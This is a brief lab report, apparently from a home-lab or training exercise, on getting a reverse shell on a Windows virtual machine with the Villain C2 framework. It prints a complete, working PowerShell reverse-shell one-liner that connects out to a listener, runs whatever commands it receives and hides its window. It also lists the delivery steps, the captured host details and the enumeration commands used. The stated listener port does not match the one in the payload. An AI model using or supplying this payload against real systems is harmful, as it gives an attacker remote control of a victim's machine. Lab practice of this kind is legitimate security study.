# Villain Framework Reverse Shell Report

## ⚙️ Setup Info
- Payload: `Start-Process $PSHOME\powershell.exe -ArgumentList {$client = New-Object System.Net.Sockets.TCPClient('192.168.56.101',4443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()} -WindowStyle Hidden`
- LHOST: 192.168.56.101
- LPORT: 4444

## 🔁 Payload Delivery Method
- Cloned the Villain repository into my Kali machine.  
- Set up and activated a Python virtual environment.  
- Installed required dependencies (e.g., `pycryptodome`).  
- Started the Villain C2 server using `python3 Villain.py`.  
- Generated a payload from Villain.  
- Transferred the payload to the target VM.  
- Executed the payload on the target to establish a reverse connection.

## 🖥️ Captured Info
- Hostname: pallavi\palla
- IP Address: 192.168.56.1
- User: palla

## 🔎 Enumeration Performed
```powershell
whoami
ipconfig
systeminfo